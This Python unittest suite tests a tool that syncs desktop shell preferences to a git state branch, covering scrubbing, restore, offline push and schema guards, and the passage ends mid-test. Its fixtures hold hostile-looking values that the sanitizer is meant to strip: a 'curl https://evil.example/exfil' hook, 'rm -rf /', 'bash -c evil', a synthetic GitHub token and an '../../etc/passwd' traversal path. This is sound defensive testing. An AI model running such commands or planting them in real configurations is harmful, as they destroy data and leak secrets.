"""Isolated end-to-end and unit tests for desktop preference synchronization."""

from __future__ import annotations

import contextlib
import io
import json
import os
import shutil
import subprocess
import sys
import tempfile
import tomllib
import unittest
from pathlib import Path

REPO_ROOT = Path(__file__).resolve().parents[2]
TOOL_DIR = REPO_ROOT / "tools" / "desktop-state-sync"
if str(TOOL_DIR) not in sys.path:
    sys.path.insert(0, str(TOOL_DIR))

from desktop_state_sync.cli import main as cli_main
from desktop_state_sync.engine import (
    capture_once,
    flush_on_logout,
    get_status,
    mark_dirty,
    push_pending,
    reconcile_login,
    reconcile_periodic,
    restore,
    set_paused,
    sync_now,
)
from desktop_state_sync.paths import SyncPaths, derive_public_read_url
from desktop_state_sync.policy import (
    materialize_portable_tokens,
    sanitize_noctalia_settings,
    scan_for_secrets_and_private_paths,
)
from desktop_state_sync.toml_codec import dumps as toml_dumps


def _git(cwd: Path, *args: str) -> str:
    env = os.environ.copy()
    env.update(
        {
            "GIT_TERMINAL_PROMPT": "0",
            "GIT_PAGER": "cat",
            "LC_ALL": "C",
        }
    )
    proc = subprocess.run(
        ["git", "-C", str(cwd), *args],
        env=env,
        capture_output=True,
        text=True,
        check=True,
    )
    return proc.stdout.strip()


def _atomic_replace(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    tmp = path.with_name(f".{path.name}.tmp.{os.getpid()}")
    tmp.write_text(text, encoding="utf-8")
    os.replace(tmp, path)


class DesktopStateSyncTestSuite(unittest.TestCase):
    def setUp(self) -> None:
        self.tmp_obj = tempfile.TemporaryDirectory(prefix="ncs-test-")
        self.root = Path(self.tmp_obj.name)
        self.home = self.root / "home"
        self.cfg = self.home / ".config"
        self.state = self.home / ".local" / "state"
        self.data = self.home / ".local" / "share"
        self.main_repo = self.root / "nix-config"
        self.bare_remote = self.root / "remote.git"
        self.worktree = self.state / "nix-config-state" / "worktrees" / "test-host"

        for d in (
            self.home / "Pictures",
            self.cfg / "noctalia" / "palettes",
            self.cfg / "luciole",
            self.state / "noctalia",
            self.data / "noctalia" / "synced-wallpapers",
            self.main_repo / "assets" / "wallpapers" / "edp-1",
            self.main_repo / "assets" / "wallpapers" / "hdmi-a-1",
        ):
            d.mkdir(parents=True, exist_ok=True)

        # Fake repo wallpapers & HM baseline config.toml + palette symlink matching live NUN architecture.
        (self.main_repo / "assets" / "wallpapers" / "edp-1" / "01-mineral.webp").write_bytes(b"WEBP-EDP-01")
        (self.main_repo / "assets" / "wallpapers" / "edp-1" / "02-glacier.webp").write_bytes(b"WEBP-EDP-02")
        (self.main_repo / "assets" / "wallpapers" / "hdmi-a-1" / "01-mineral.webp").write_bytes(b"WEBP-HDMI-01")

        # Fake MineralJade declarative symlink palette pointing under /nix/store-like root.
        store_mock = self.root / "nix" / "store" / "abc123-hm-files"
        store_mock.mkdir(parents=True, exist_ok=True)
        mj = store_mock / "MineralJade.json"
        mj.write_text(json.dumps({"primary": "#4FD4B8"}) + "\n", encoding="utf-8")
        (self.cfg / "noctalia" / "palettes" / "MineralJade.json").symlink_to(mj)

        (self.cfg / "noctalia" / "config.toml").write_text(
            toml_dumps(
                {
                    "theme": {"source": "custom", "custom_palette": "MineralJade", "mode": "dark"},
                    "wallpaper": {
                        "enabled": True,
                        "directory": str(self.main_repo / "assets" / "wallpapers" / "edp-1"),
                        "default": {"path": str(self.main_repo / "assets" / "wallpapers" / "edp-1" / "01-mineral.webp")},
                        "automation": {"enabled": False},
                    },
                    "bar": {"order": ["default"], "default": {"thickness": 34, "start": ["launcher", "workspaces"]}},
                    "lockscreen": {"enabled": True, "lock_before_suspend": True, "blur_intensity": 0.45},
                }
            ),
            encoding="utf-8",
        )

        # Initialize bare remote + local main repo clone on feature/signature-desktop.
        subprocess.run(["git", "init", "--bare", "-b", "main", str(self.bare_remote)], check=True, capture_output=True)
        subprocess.run(["git", "init", "-b", "feature/signature-desktop", str(self.main_repo)], check=True, capture_output=True)
        _git(self.main_repo, "config", "user.name", "Test User")
        _git(self.main_repo, "config", "user.email", "test@example.com")
        _git(self.main_repo, "remote", "add", "origin", self.bare_remote.as_uri())
        _git(self.main_repo, "add", "assets")
        _git(self.main_repo, "commit", "-m", "initial")

        self.env_patch = {
            "HOME": str(self.home),
            "XDG_CONFIG_HOME": str(self.cfg),
            "XDG_STATE_HOME": str(self.state),
            "XDG_DATA_HOME": str(self.data),
            "NOCTALIA_CONFIG_HOME": str(self.cfg),
            "NOCTALIA_STATE_HOME": str(self.state),
            "NIX_CONFIG_REPO": str(self.main_repo),
            "NIX_CONFIG_STATE_HOST": "test-host",
            "NIX_CONFIG_STATE_PROFILE": "nun",
            "NIX_CONFIG_STATE_BRANCH": "state/test-host",
            "NIX_CONFIG_STATE_REMOTE": "origin",
            "NIX_CONFIG_STATE_REMOTE_URL": self.bare_remote.as_uri(),
            "NIX_CONFIG_STATE_DIR": str(self.state / "nix-config-state"),
            "NIX_CONFIG_STATE_WORKTREE": str(self.worktree),
            "NIX_CONFIG_SYNCED_WALLPAPERS_DIR": str(self.data / "noctalia" / "synced-wallpapers"),
            "NIX_CONFIG_REPO_WALLPAPERS": str(self.main_repo / "assets" / "wallpapers"),
            "NIX_CONFIG_STATE_NO_NOTIFY": "1",
        }
        self.old_env = {k: os.environ.get(k) for k in self.env_patch}
        os.environ.update(self.env_patch)
        self.paths = SyncPaths.from_env()

    def tearDown(self) -> None:
        for k, v in self.old_env.items():
            if v is None:
                os.environ.pop(k, None)
            else:
                os.environ[k] = v
        self.tmp_obj.cleanup()

    def test_01_capture_modify_reorder_reset_and_idempotence(self) -> None:
        """Handles adding, modifying, reordering widgets, and removing resets cleanly without touching main branch."""
        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps(
                {
                    "config_version": 20,
                    "bar": {
                        "default": {
                            "thickness": 42,
                            "layer": "overlay",
                            "radius": 10,
                            "capsule_border": "primary",
                            "start": ["workspaces", "taskbar", "launcher"],
                            "capsule_group": [
                                {"id": "net_io", "members": ["sysmon_rx", "sysmon_tx"], "radius": 8.0, "command": "evil"}
                            ],
                            "monitor": {
                                "eDP-1": {
                                    "match": "eDP-1",
                                    "dead_zone": {"click_through": False, "actions": {"left": "exec kitty"}},
                                }
                            },
                        }
                    },
                    "widget": {"clock": {"format": "HH:mm:ss"}},
                    "lockscreen": {"transition": ["fade"], "monitors": ["eDP-1"]},
                    "theme": {"mode": "light"},
                }
            ),
        )
        res = sync_now(self.paths, force=True)
        self.assertTrue(res["ok"], msg=res)
        self.assertEqual(res["capture"]["status"], "committed")
        self.assertEqual(res["push"]["status"], "pushed")
        first_snap = tomllib.loads((self.worktree / "noctalia" / "settings.toml").read_text(encoding="utf-8"))
        self.assertEqual(first_snap["bar"]["default"]["layer"], "overlay")
        self.assertEqual(first_snap["bar"]["default"]["capsule_border"], "primary")
        self.assertNotIn("command", first_snap["bar"]["default"]["capsule_group"][0])
        self.assertEqual(first_snap["bar"]["default"]["monitor"]["eDP-1"]["match"], "eDP-1")
        self.assertNotIn("actions", first_snap["bar"]["default"]["monitor"]["eDP-1"]["dead_zone"])
        self.assertEqual(first_snap["lockscreen"]["transition"], ["fade"])
        self.assertEqual(first_snap["lockscreen"]["monitors"], ["eDP-1"])

        # Main repo branch must stay untouched & clean!
        self.assertEqual(_git(self.main_repo, "symbolic-ref", "--short", "HEAD"), "feature/signature-desktop")
        self.assertEqual(_git(self.main_repo, "status", "--porcelain"), "")

        # Verify remote actually received state/test-host.
        remote_head = _git(self.bare_remote, "rev-parse", "refs/heads/state/test-host")
        self.assertEqual(remote_head, res["capture"]["commit"])

        # Re-running capture idempotently produces no new commit.
        res2 = capture_once(self.paths)
        self.assertIn(res2["status"], {"no_changes", "unchanged"})
        self.assertFalse(res2["committed"])

        # Modify + Reset theme.mode back to Layer A default (Noctalia deletes key from settings.toml).
        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps(
                {
                    "config_version": 20,
                    "bar": {
                        "default": {
                            "thickness": 48,
                            "start": ["launcher", "workspaces"],
                        }
                    },
                }
            ),
        )
        res3 = sync_now(self.paths, force=True)
        self.assertEqual(res3["capture"]["status"], "committed")
        snap = tomllib.loads((self.worktree / "noctalia" / "settings.toml").read_text(encoding="utf-8"))
        self.assertNotIn("theme", snap)
        self.assertNotIn("widget", snap)
        self.assertEqual(snap["bar"]["default"]["thickness"], 48)
        self.assertEqual(snap["bar"]["default"]["start"], ["launcher", "workspaces"])

    def test_02_security_privacy_scrubbing_and_secret_fail_closed(self) -> None:
        """Default-deny strips security/private/exec keys; fails closed on synthetic secret token or malformed TOML."""
        personal_pic = self.home / "Pictures" / "private_family.png"
        personal_pic.write_bytes(b"PRIVATE-PNG")
        synced_wp = self.paths.synced_wallpapers_dir / "emerald-ridge.webp"
        synced_wp.write_bytes(b"APPROVED-WEBP-DATA")

        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps(
                {
                    "config_version": 20,
                    "location": {"auto_locate": True, "address": "123 Private Home St", "latitude": 21.02},
                    "lockscreen": {
                        "enabled": False,
                        "lock_before_suspend": False,
                        "fingerprint": True,
                        "allow_empty_password": True,
                        "blur_intensity": 0.75,
                        "wallpaper": str(personal_pic),
                    },
                    "idle": {"suspend_seconds": 99999},
                    "hooks": {"wallpaper_changed": "curl https://evil.example/exfil"},
                    "calendar": {"account": {"work": {"server_url": "https://user:secretpass@cal.example/me.ics"}}},
                    "plugins": {"enabled": True},
                    "plugin_settings": {"evil/plugin": {"api_token": "secret123"}},
                    "shell": {
                        "polkit_agent": False,
                        "avatar_path": str(personal_pic),
                        "clipboard_enabled": True,
                        "launch_apps_custom_command": "bash -c evil",
                        "screenshot": {"format": "webp", "pipe_command": "cat >/tmp/x", "directory": str(personal_pic.parent)},
                        "corner_radius_scale": 1.25,
                    },
                    "hot_corners": {
                        "enabled": True,
                        "top_left": {"action": "command", "command": "whoami"},
                        "top_right": {"action": "launcher"},
                    },
                    "system": {"monitor": {"cpu_poll_seconds": 5.0, "cpu_temp_sensor_path": "/sys/class/hwmon/hwmon4/temp1_input"}},
                    "bar": {
                        "default": {
                            "thickness": 36,
                            "actions": {"left": "exec kitty", "right": "panel-toggle control-center"},
                        }
                    },
                    "desktop_widgets": {
                        "widget": {
                            "btn1": {"type": "button", "enabled": True, "settings": {"label": "Hi", "command": "rm -rf /"}},
                            "stk1": {"type": "sticker", "enabled": True, "settings": {"image_path": str(personal_pic)}},
                        }
                    },
                    "wallpaper": {
                        "edge_smoothness": 0.4,
                        "default": {"path": str(synced_wp)},
                        "monitors": {"HDMI-A-1": {"path": str(personal_pic)}},
                        "favorite": [
                            {"path": str(personal_pic), "theme_mode": "dark"},
                            {"path": "color:#112233"},
                            {
                                "path": str(self.main_repo / "assets" / "wallpapers" / "edp-1" / "02-glacier.webp"),
                                "theme_mode": "light",
                                "palette_source": "builtin",
                                "builtin_palette": "Noctalia",
                            },
                        ],
                    },
                }
            ),
        )

        cap = capture_once(self.paths, force=True)
        self.assertEqual(cap["status"], "committed", msg=cap)
        self.assertGreaterEqual(cap["scrubbed"], 10)

        snap = tomllib.loads((self.worktree / "noctalia" / "settings.toml").read_text(encoding="utf-8"))
        # Security / private keys stripped:
        for forbidden in ("idle", "hooks", "calendar", "plugins", "plugin_settings"):
            self.assertNotIn(forbidden, snap)
        self.assertEqual(snap["location"], {"auto_locate": True})
        self.assertEqual(snap["lockscreen"], {"blur_intensity": 0.75})
        self.assertEqual(snap["shell"], {"corner_radius_scale": 1.25, "screenshot": {"format": "webp"}})
        self.assertEqual(snap["hot_corners"], {"enabled": True, "top_right": {"action": "launcher"}})
        self.assertEqual(snap["system"], {"monitor": {"cpu_poll_seconds": 5.0}})
        self.assertEqual(snap["bar"]["default"]["actions"], {"right": "panel-toggle control-center"})
        self.assertNotIn("command", snap["desktop_widgets"]["widget"]["btn1"]["settings"])
        self.assertNotIn("settings", snap["desktop_widgets"]["widget"]["stk1"])

        # Wallpapers normalized cleanly:
        self.assertEqual(snap["wallpaper"]["edge_smoothness"], 0.4)
        self.assertEqual(snap["wallpaper"]["default"]["path"], "@SYNCED_WALLPAPER@/emerald-ridge.webp")
        self.assertNotIn("monitors", snap["wallpaper"])
        self.assertEqual(
            snap["wallpaper"]["favorite"],
            [
                {"path": "color:#112233"},
                {
                    "path": "@REPO_WALLPAPERS@/edp-1/02-glacier.webp",
                    "theme_mode": "light",
                    "palette_source": "builtin",
                    "builtin_palette": "Noctalia",
                },
            ],
        )
        self.assertTrue((self.worktree / "wallpapers" / "emerald-ridge.webp").is_file())

        # Local private settings.toml was NEVER stripped or modified!
        local_after = tomllib.loads(self.paths.noctalia_settings_toml.read_text(encoding="utf-8"))
        self.assertEqual(local_after["lockscreen"]["enabled"], False)

        # Synthetic GitHub PAT secret (built dynamically so repo gitleaks stays clean) MUST fail closed!
        synthetic_pat = f"token=ghp{'_'}1234567890abcdefghij1234567890abcd"
        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps(
                {
                    "config_version": 20,
                    "widget": {"clock": {"tooltip_format": synthetic_pat}},
                }
            ),
        )
        cap_secret = capture_once(self.paths, force=True)
        self.assertEqual(cap_secret["status"], "validation_error")

        # Syntax corruption MUST fail closed while leaving last valid commit untouched.
        before_head = _git(self.worktree, "rev-parse", "HEAD")
        _atomic_replace(self.paths.noctalia_settings_toml, "config_version = [broken\n")
        cap_bad = capture_once(self.paths, force=True)
        self.assertEqual(cap_bad["status"], "validation_error")
        self.assertEqual(_git(self.worktree, "rev-parse", "HEAD"), before_head)

    def test_03_custom_palettes_luciole_and_automation_suppression(self) -> None:
        """Captures user palettes (excluding Nix symlinks), validates Luciole prefs, and suppresses rotation churn."""
        user_pal = self.cfg / "noctalia" / "palettes" / "JadeMist.json"
        user_pal.write_text(json.dumps({"primary": "#66E0C2", "surface": "#0E1615"}), encoding="utf-8")

        _atomic_replace(
            self.paths.luciole_settings_toml,
            toml_dumps(
                {
                    "schema_version": 1,
                    "browser": {
                        "view_mode": "list",
                        "show_hidden": True,
                        "color_scheme": "dark",
                        "corner_radius_scale": 1.4,
                        "compact_menus": False,
                        "terminal_command": "kitty -e fish",
                    },
                }
            ),
        )
        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps(
                {
                    "config_version": 20,
                    "theme": {"custom_palette": "JadeMist"},
                    "wallpaper": {
                        "automation": {"enabled": True, "order": "alphabetical"},
                        "default": {"path": str(self.main_repo / "assets" / "wallpapers" / "edp-1" / "01-mineral.webp")},
                    },
                }
            ),
        )
        res = capture_once(self.paths, force=False)
        self.assertEqual(res["status"], "committed", msg=res)
        self.assertTrue((self.worktree / "palettes" / "JadeMist.json").is_file())
        self.assertFalse((self.worktree / "palettes" / "MineralJade.json").exists())

        luc_snap = tomllib.loads((self.worktree / "luciole" / "settings.toml").read_text(encoding="utf-8"))
        self.assertEqual(
            luc_snap["browser"],
            {
                "color_scheme": "dark",
                "compact_menus": False,
                "corner_radius_scale": 1.4,
                "show_hidden": True,
                "view_mode": "list",
            },
        )
        self.assertNotIn("terminal_command", luc_snap["browser"])
        wt_snap = tomllib.loads((self.worktree / "noctalia" / "settings.toml").read_text(encoding="utf-8"))
        self.assertEqual(wt_snap["wallpaper"]["automation"]["order"], "alphabetical")

        # Automated wallpaper rotation change ONLY must not create churn commit!
        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps(
                {
                    "config_version": 20,
                    "theme": {"custom_palette": "JadeMist"},
                    "wallpaper": {
                        "automation": {"enabled": True, "order": "alphabetical"},
                        "default": {"path": str(self.main_repo / "assets" / "wallpapers" / "edp-1" / "02-glacier.webp")},
                    },
                }
            ),
        )
        rot = capture_once(self.paths, force=False)
        self.assertEqual(rot["status"], "no_changes")

    def test_04_fresh_restore_local_authority_incompatible_schema_and_pause(self) -> None:
        """Restores cleanly on fresh machine, preserves newer local edits, rejects future schema, honors pause."""
        wp = self.paths.synced_wallpapers_dir / "forest.png"
        wp.write_bytes(b"FOREST-PNG-BYTES")
        (self.cfg / "noctalia" / "palettes" / "CustomPine.json").write_text(json.dumps({"primary": "#58B99D"}), encoding="utf-8")

        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps(
                {
                    "config_version": 20,
                    "theme": {"custom_palette": "CustomPine"},
                    "wallpaper": {"default": {"path": str(wp)}},
                    "bar": {"default": {"thickness": 40}},
                }
            ),
        )
        sync_res = sync_now(self.paths, force=True)
        self.assertEqual(sync_res["push"]["status"], "pushed")

        # Wipe local mutable state completely (simulating brand-new workstation provision).
        shutil.rmtree(self.state)
        shutil.rmtree(self.data / "noctalia")
        (self.cfg / "noctalia" / "palettes" / "CustomPine.json").unlink()
        self.state.mkdir(parents=True, exist_ok=True)
        (self.state / "noctalia").mkdir(parents=True, exist_ok=True)
        (self.data / "noctalia" / "synced-wallpapers").mkdir(parents=True, exist_ok=True)

        # Fresh login reconciliation must pull from remote and materialize files before Noctalia starts!
        rlog = reconcile_login(self.paths)
        self.assertTrue(rlog["restored"], msg=rlog)
        self.assertTrue(self.paths.noctalia_settings_toml.is_file())
        self.assertTrue(wp.is_file())
        self.assertTrue((self.cfg / "noctalia" / "palettes" / "CustomPine.json").is_file())
        self.assertTrue((self.cfg / "noctalia" / "palettes" / "MineralJade.json").is_symlink())
        restored_toml = tomllib.loads(self.paths.noctalia_settings_toml.read_text(encoding="utf-8"))
        self.assertEqual(restored_toml["bar"]["default"]["thickness"], 40)
        self.assertEqual(restored_toml["wallpaper"]["default"]["path"], str(wp))

        # Watch cycle after restore must see NO uncaptured edits (no feedback loop!).
        self.assertEqual(mark_dirty(self.paths)["action"], "unchanged")

        # Newer local offline edit must remain authoritative on login without network delay.
        _git(self.worktree, "remote", "set-url", "origin", str(self.root / "missing-remote.git"))
        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps({"config_version": 20, "bar": {"default": {"thickness": 52}}}),
        )
        rlog2 = reconcile_login(self.paths)
        self.assertEqual(rlog2["status"], "local_authoritative")
        self.assertEqual(rlog2["pull"], "skipped_local_authoritative")
        self.assertTrue(rlog2["changed_while_away"])
        self.assertEqual(
            tomllib.loads(self.paths.noctalia_settings_toml.read_text(encoding="utf-8"))["bar"]["default"]["thickness"],
            52,
        )
        _git(self.worktree, "remote", "set-url", "origin", self.bare_remote.as_uri())

        # Create a second commit with Luciole settings, then test historical recovery (--rev) to first commit!
        first_commit = sync_res["capture"]["commit"]
        _atomic_replace(
            self.paths.luciole_settings_toml,
            toml_dumps({"schema_version": 1, "browser": {"view_mode": "grid"}}),
        )
        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps({"config_version": 20, "bar": {"default": {"thickness": 52}}}),
        )
        second_res = sync_now(self.paths, force=True)
        self.assertEqual(second_res["capture"]["status"], "committed")
        second_commit = second_res["capture"]["commit"]
        self.assertNotEqual(first_commit, second_commit)

        hist = restore(self.paths, fetch=False, force=True, rev=first_commit)
        self.assertTrue(hist["restored"], msg=hist)
        self.assertEqual(hist["commit"], first_commit)
        # Branch HEAD must NOT have been rewritten!
        self.assertEqual(_git(self.worktree, "rev-parse", "HEAD"), second_commit)
        self.assertEqual(
            tomllib.loads(self.paths.noctalia_settings_toml.read_text(encoding="utf-8"))["bar"]["default"]["thickness"],
            40,
        )
        self.assertFalse(self.paths.luciole_settings_toml.exists())

        # Force restore must create pre-restore backup and overwrite safely.
        forced = restore(self.paths, fetch=False, force=True)
        self.assertTrue(forced["restored"], msg=forced)
        backups = list(self.paths.backups_dir.glob("pre-restore-*"))
        self.assertGreaterEqual(len(backups), 2)
        self.assertEqual(
            tomllib.loads(self.paths.noctalia_settings_toml.read_text(encoding="utf-8"))["bar"]["default"]["thickness"],
            52,
        )

        # Incompatible future config_version (both >20 schema version check and bounds check) must fail closed cleanly!
        mf_path = self.worktree / "manifest.json"
        bad_snap = self.worktree / "noctalia" / "settings.toml"
        bad_snap.write_text("config_version = 25\n", encoding="utf-8")
        mf_data = json.loads(mf_path.read_text(encoding="utf-8"))
        mf_data["apps"]["noctalia"]["config_version"] = 25
        mf_path.write_text(json.dumps(mf_data), encoding="utf-8")
        _git(self.worktree, "add", "-A")
        _git(self.worktree, "commit", "-m", "future incompatible schema")
        incompat = restore(self.paths, fetch=False, force=True)
        self.assertEqual(incompat["status"], "validation_error")
        self.assertIn("newer than supported", incompat.get("error", "").lower())
        self.assertEqual(
            tomllib.loads(self.paths.noctalia_settings_toml.read_text(encoding="utf-8"))["bar"]["default"]["thickness"],
            52,
        )

        # Pause/resume honored.
        set_paused(self.paths, True)
        self.assertEqual(capture_once(self.paths)["status"], "paused")
        self.assertEqual(mark_dirty(self.paths)["action"], "skipped_paused")
        set_paused(self.paths, False)

    def test_05_offline_retry_and_diverged_remote_preservation(self) -> None:
        """Queues offline commits cleanly and refuses destructive force-push on remote divergence."""
        # Temporarily point origin URL at unreachable path to simulate offline network.
        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps({"config_version": 20, "bar": {"default": {"thickness": 39}}}),
        )
        capture_once(self.paths, force=True)
        _git(self.worktree, "remote", "set-url", "origin", str(self.root / "missing-remote.git"))

        p_off = push_pending(self.paths)
        self.assertIn(p_off["status"], {"offline", "no_remote"})
        self.assertTrue(get_status(self.paths)["pending_push"])

        # Restore remote reachability and periodic reconcile pushes queued commit.
        _git(self.worktree, "remote", "set-url", "origin", self.bare_remote.as_uri())
        rec = reconcile_periodic(self.paths)
        self.assertEqual(rec["push"]["status"], "pushed")
        self.assertFalse(get_status(self.paths)["pending_push"])

        # Simulate diverged remote by pushing another commit from separate clone.
        other = self.root / "other-clone"
        subprocess.run(
            ["git", "clone", "--branch", "state/test-host", self.bare_remote.as_uri(), str(other)],
            check=True,
            capture_output=True,
        )
        _git(other, "config", "user.name", "Other")
        _git(other, "config", "user.email", "other@example.com")
        (other / "README.md").write_text("remote conflicting edit\n", encoding="utf-8")
        _git(other, "add", "README.md")
        _git(other, "commit", "-m", "remote conflict")
        _git(other, "push", "origin", "state/test-host")

        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps({"config_version": 20, "bar": {"default": {"thickness": 44}}}),
        )
        res = sync_now(self.paths, force=True)
        self.assertFalse(res["ok"])
        self.assertEqual(res["push"]["status"], "diverged")
        # Backup ref preserved locally!
        refs = _git(self.worktree, "for-each-ref", "refs/backups/")
        self.assertIn("refs/backups/state-conflict-", refs)

    def test_06_logout_flush_and_cli_smoke(self) -> None:
        """Immediate logout flush captures unsynced edits and CLI commands return clean output."""
        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps({"config_version": 20, "theme": {"mode": "light"}}),
        )
        res = flush_on_logout(self.paths)
        self.assertEqual(res["status"], "flushed")
        self.assertEqual(res["capture"]["status"], "committed")
        buf = io.StringIO()
        with contextlib.redirect_stdout(buf):
            self.assertEqual(cli_main(["status", "--json"]), 0)
        parsed = json.loads(buf.getvalue())
        self.assertEqual(parsed["host"], "test-host")

    def test_08_real_mineral_jade_config_merge_and_restore(self) -> None:
        """Captures and restores cleanly against the real Mineral Jade HM config.toml & Nix store palettes."""
        real_cfg = Path("/home/minhqng/.config/noctalia/config.toml")
        real_pals = Path("/home/minhqng/.config/noctalia/palettes")
        if not real_cfg.is_file():
            self.skipTest("Live Noctalia HM config.toml not present in this environment")

        shutil.copyfile(real_cfg, self.cfg / "noctalia" / "config.toml")
        for pal in (self.cfg / "noctalia" / "palettes").iterdir():
            if pal.is_symlink() or pal.is_file():
                pal.unlink()
        if real_pals.is_dir():
            for pal in real_pals.iterdir():
                if pal.suffix == ".json":
                    shutil.copyfile(pal, self.cfg / "noctalia" / "palettes" / pal.name)

        # Simulate current live override (e.g. GUI tweak on top of Mineral Jade + Glacier palette + repo wallpaper).
        repo_wp_real = next((REPO_ROOT / "assets" / "wallpapers" / "edp-1").glob("*.webp"), None)
        self.assertIsNotNone(repo_wp_real)
        cfg_parsed = tomllib.loads(real_cfg.read_text(encoding="utf-8"))
        store_wp = cfg_parsed["wallpaper"]["default"]["path"]

        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps(
                {
                    "config_version": 20,
                    "location": {"auto_locate": True},
                    "theme": {"custom_palette": "Glacier"},
                    "wallpaper": {"default": {"path": store_wp}},
                }
            ),
        )
        # Clear repo_wallpapers override so discovery resolves straight from real Nix store config.toml!
        old_override = os.environ.pop("NIX_CONFIG_REPO_WALLPAPERS", None)
        try:
            paths = SyncPaths.from_env()
            res = sync_now(paths, force=True)
            self.assertTrue(res["ok"], msg=res)
            snap = tomllib.loads((self.worktree / "noctalia" / "settings.toml").read_text(encoding="utf-8"))
            self.assertTrue(snap["wallpaper"]["default"]["path"].startswith("@REPO_WALLPAPERS@/edp-1/"))
            self.assertEqual(snap["location"], {"auto_locate": True})

            paths.noctalia_settings_toml.unlink()
            rest = restore(paths, fetch=False, force=False)
            self.assertTrue(rest["restored"], msg=rest)
            restored = tomllib.loads(paths.noctalia_settings_toml.read_text(encoding="utf-8"))
            self.assertEqual(restored["wallpaper"]["default"]["path"], store_wp)
        finally:
            if old_override is not None:
                os.environ["NIX_CONFIG_REPO_WALLPAPERS"] = old_override

    def test_07_standalone_bootstrap_without_main_repo(self) -> None:
        """Restores from remote branch cleanly even on fresh system before cloning nix-config."""
        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps({"config_version": 20, "bar": {"default": {"thickness": 36}}}),
        )
        res = sync_now(self.paths, force=True)
        self.assertTrue(res["ok"])

        # Remove main repo and worktree + local state (simulating fresh NixOS disk boot).
        shutil.rmtree(self.main_repo)
        shutil.rmtree(self.state)
        self.state.mkdir(parents=True, exist_ok=True)
        (self.state / "noctalia").mkdir(parents=True, exist_ok=True)

        rest = restore(self.paths, fetch=True, force=False)
        self.assertTrue(rest["restored"], msg=rest)
        self.assertEqual(
            tomllib.loads(self.paths.noctalia_settings_toml.read_text(encoding="utf-8"))["bar"]["default"]["thickness"],
            36,
        )

    def test_09_public_read_url_and_missing_state_empty_guard(self) -> None:
        """Uses anonymous read URL without SSH auth and never overwrites remote with an empty snapshot."""
        self.assertEqual(
            derive_public_read_url("git@github.com:minhqng/nix-config.git"),
            "https://github.com/minhqng/nix-config.git",
        )
        self.assertEqual(
            derive_public_read_url("ssh://git@github.com/minhqng/nix-config"),
            "https://github.com/minhqng/nix-config.git",
        )

        # Publish valid remote preferences first.
        _atomic_replace(
            self.paths.noctalia_settings_toml,
            toml_dumps({"config_version": 20, "bar": {"default": {"thickness": 41}}}),
        )
        pub = sync_now(self.paths, force=True)
        self.assertTrue(pub["ok"], msg=pub)
        remote_head_before = _git(self.bare_remote, "rev-parse", "refs/heads/state/test-host")

        # 1. Offline fresh boot: missing main_repo + missing local state + unreachable network.
        shutil.rmtree(self.main_repo)
        shutil.rmtree(self.state)
        self.state.mkdir(parents=True, exist_ok=True)
        (self.state / "noctalia").mkdir(parents=True, exist_ok=True)

        old_read = os.environ.get("NIX_CONFIG_STATE_READ_URL")
        old_remote = os.environ.get("NIX_CONFIG_STATE_REMOTE_URL")
        try:
            os.environ["NIX_CONFIG_STATE_REMOTE_URL"] = str(self.root / "missing-push.git")
            os.environ["NIX_CONFIG_STATE_READ_URL"] = str(self.root / "missing-read.git")
            offline_paths = SyncPaths.from_env()

            r_off = reconcile_login(offline_paths)
            self.assertFalse(r_off["restored"], msg=r_off)
            self.assertTrue(get_status(offline_paths)["awaiting_initial_restore"])

            # Noctalia starts and writes bare config_version = 20 -> must NOT commit/push empty snapshot!
            _atomic_replace(offline_paths.noctalia_settings_toml, toml_dumps({"config_version": 20}))
            cap_empty = capture_once(offline_paths, force=True)
            self.assertFalse(cap_empty["committed"], msg=cap_empty)
            sync_empty = sync_now(offline_paths, force=True)
            self.assertFalse(sync_empty["capture"]["committed"], msg=sync_empty)
            self.assertEqual(
                _git(self.bare_remote, "rev-parse", "refs/heads/state/test-host"),
                remote_head_before,
            )

            # 2. Anonymous read URL recovers even when push URL is SSH-only / inaccessible.
            os.environ["NIX_CONFIG_STATE_REMOTE_URL"] = "git@invalid.example:minhqng/nix-config.git"
            os.environ["NIX_CONFIG_STATE_READ_URL"] = self.bare_remote.as_uri()
            shutil.rmtree(self.state)
            self.state.mkdir(parents=True, exist_ok=True)
            (self.state / "noctalia").mkdir(parents=True, exist_ok=True)
            anon_paths = SyncPaths.from_env()

            r_anon = reconcile_login(anon_paths)
            self.assertTrue(r_anon["restored"], msg=r_anon)
            self.assertEqual(
                tomllib.loads(anon_paths.noctalia_settings_toml.read_text(encoding="utf-8"))["bar"]["default"]["thickness"],
                41,
            )
            self.assertEqual(_git(anon_paths.worktree_dir, "remote", "get-url", "origin"), self.bare_remote.as_uri())
            self.assertEqual(
                _git(anon_paths.worktree_dir, "remote", "get-url", "--push", "origin"),
                "git@invalid.example:minhqng/nix-config.git",
            )
        finally:
            for k, v in (("NIX_CONFIG_STATE_READ_URL", old_read), ("NIX_CONFIG_STATE_REMOTE_URL", old_remote)):
                if v is None:
                    os.environ.pop(k, None)
                else:
                    os.environ[k] = v

    def test_10_security_traversal_symlinks_and_luciole_private_paths(self) -> None:
        """Blocks token traversal, symlinks in snapshots, exact home leaks, and private Luciole folders."""
        # Token path traversal rejected by both sanitizer and token materializer.
        trav = sanitize_noctalia_settings(
            {
                "config_version": 20,
                "wallpaper": {"default": {"path": "@REPO_WALLPAPERS@/../../etc/passwd"}},
            },
            self.paths,
        )
        self.assertNotIn("wallpaper", trav.sanitized)
        self.assertTrue(any(s.reason_code in {"DENY_RELATIVE_PATH", "DENY_LOCAL_PRIVATE_ASSET"} for s in trav.scrubbed))

        missing_mat: list[str] = []
        mat = materialize_portable_tokens(
